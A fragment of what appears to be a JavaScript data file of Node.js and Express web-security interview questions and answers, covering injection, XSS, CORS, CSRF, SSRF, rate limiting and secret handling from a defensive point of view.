    { q: "exec vs execFile?", a: "<p><code>exec</code> runs a string through a shell (injection). <code>execFile</code>/<code>spawn</code> with an args array and no shell treats input as one argument.</p>" },
    { q: "Prototype pollution?", a: "<p><code>__proto__</code>/<code>constructor</code> keys through a merge write to <code>Object.prototype</code>, affecting every object. Don't deep-merge raw input; block those keys; use Map.</p>" },
    { q: "XSS primary fix?", a: "<p>Context-aware output encoding at render time (JSX <code>{x}</code>, <code>textContent</code>), plus CSP as a second layer.</p>" },
    { q: "When is CSRF a risk?", a: "<p>When the browser sends credentials automatically (cookies). Bearer headers aren't sent cross-site automatically.</p>" },
    { q: "Is CORS a security control for your API?", a: "<p>No. It's a browser rule for which origins may read responses. curl and servers ignore it. Auth protects the API.</p>" },
    { q: "Key security headers for a JSON API?", a: "<p>CSP <code>default-src 'none'; frame-ancestors 'none'</code>, <code>nosniff</code>, HSTS, Referrer-Policy; remove X-Powered-By.</p>" },
    { q: "Rate limiting pitfalls?", a: "<p>In-memory is per process (use Redis), <code>trust proxy</code> must match your proxies, add per-account limits, return 429 + Retry-After.</p>" },
    { q: "Path traversal fix?", a: "<p><code>path.resolve(base, input)</code> then <code>startsWith(base + path.sep)</code>; better: random server-side names.</p>" },
    { q: "SSRF defence in one breath?", a: "<p>https only, resolve DNS, block internal ranges for every address, connect to the checked IP, re-check redirects, timeouts, egress controls.</p>" },
    { q: "Secret pushed to GitHub: first step?", a: "<p>Rotate/revoke it. Then check for misuse, clean history, add scanning.</p>" },
    { q: "Why does async not stop ReDoS?", a: "<p>Regex matching is synchronous CPU work on the main thread; it blocks the event loop.</p>" },
  ],

  boss: [
    { level: "Beginner", priority: "Must know", q: "How do you prevent SQL injection in Node?",
      short: `<p>Parameterized queries everywhere: <code>?</code> or <code>$1</code> placeholders so values go to the database separately from the SQL text. For things that can't be parameters, like column names in <code>ORDER BY</code>, map user choices through an allowlist. ORMs help but their raw-query helpers can still inject. Plus a least-privilege DB user to limit the damage of any miss.</p>`,
      wrong: `<p>"Escape quotes in the input" or "we use an ORM so we're safe".</p>` },
    { level: "Beginner", priority: "Must know", q: "Does CORS protect your API from unauthorized access?",
      short: `<p>No. CORS is enforced by browsers and only decides whether a page on another origin may read our responses. Any non-browser client ignores it, and even in a browser a simple request can still reach the server. Unauthorized access is stopped by authentication and authorization. CORS should still be a strict allowlist, never reflect any origin with credentials.</p>` },
    { level: "Intermediate", priority: "Must know", q: "Walk me through securing TaskFlow's Express middleware stack, in order.",
      short: `<p>requestId first for tracing; security headers and the CORS allowlist next so even errors carry them; <code>express.json</code> with an explicit limit; public health and auth routes with a login rate limiter; <code>requireAuth</code> mounted on the protected routers; validation in controllers with allowlisted DTOs; ownership in services; parameterized repositories; then notFound and one error handler that hides 5xx details. Plus <code>x-powered-by</code> disabled and <code>trust proxy</code> set to match the deployment.</p>` },
    { level: "Intermediate", priority: "Must know", q: "What is XSS and how do React and Express split the responsibility?",
      short: `<p>XSS is attacker text running as script in another user's browser, like a task title with an <code>onerror</code> handler. React escapes text in JSX, so the risk is <code>dangerouslySetInnerHTML</code>, URLs in <code>href</code> like <code>javascript:</code>, and third-party HTML. Express stores data as data, never builds HTML from it without encoding, sends a strict CSP and <code>nosniff</code>, and serves uploads as attachments. Keeping tokens out of localStorage limits the damage if something slips.</p>` },
    { level: "Intermediate", priority: "Should know", q: "How do you rate-limit login, and what are the pitfalls?",
      short: `<p>Count attempts per IP and per account in a time window and return 429 with Retry-After once over the limit. Pitfalls: in-memory counters don't work across instances, so use Redis; <code>trust proxy</code> must be configured or <code>req.ip</code> is the proxy or spoofable; a per-IP limit alone doesn't stop botnets or credential stuffing across accounts; and the responses must not reveal whether an email exists. MFA and breached-password checks go further.</p>` },
    { level: "Senior", priority: "Should know", q: "Users can set a webhook URL. Design it so it can't be abused for SSRF.",
      short: `<p>https only, resolve the host and reject private, loopback, link-local, metadata and IPv6 internal ranges for every address, then connect to the checked IP to stop DNS rebinding. No automatic redirects, or re-validate each. Tight timeouts and response caps. Send from a worker in a network segment with egress restrictions or via a proxy, require IMDSv2 on AWS, sign payloads with HMAC, retry with backoff, and rate-limit per tenant.</p>`,
      wrong: `<p>"Block the string 'localhost' and '127.0.0.1'."</p>` },
    { level: "Senior", priority: "Must know", q: "You inherit a Node API with no security review. What do you look at first, and why?",
      short: `<p>Rank by impact and exposure. First unauthenticated routes and anything that builds SQL, shell commands or paths from input, since that's remote compromise. Then authorization on every id-taking route, which is the most common real breach. Then secrets: in the repo, logs or error responses, and rotate anything exposed. Then limits and the error handler. In parallel, <code>npm audit</code>, Node version support and a dependency inventory. I'd add two-user authorization tests to CI so fixes stay fixed.</p>` },
  ],
});
